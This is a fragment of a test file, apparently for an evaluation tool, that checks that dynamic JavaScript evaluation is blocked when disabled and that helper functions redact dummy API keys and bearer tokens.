    expect(inspected!.suite.allowDynamicJsEval).toBe(false);
    expect(inspected!.suite.description).toContain('[REDACTED]');

    // Running js-eval while allowDynamicJsEval === false blocks execution
    const blocked = evaluateJsExpression('1 + 1 === 2', '{}', {
      latencyMs: 10,
      estimatedCostUsd: 0,
      allowDynamicJsEval: false,
    });
    expect(blocked.passed).toBe(false);
    expect(blocked.status).toBe('error');

    expect(redactSecrets('Bearer sk-proj-abcdef1234567890xyz')).toContain('[REDACTED]');
    expect(stripProviderSecrets([{ ...DEFAULT_PROVIDERS[2], apiKey: 'sk-secret' }])[0].apiKey).toBe('');
  });
});
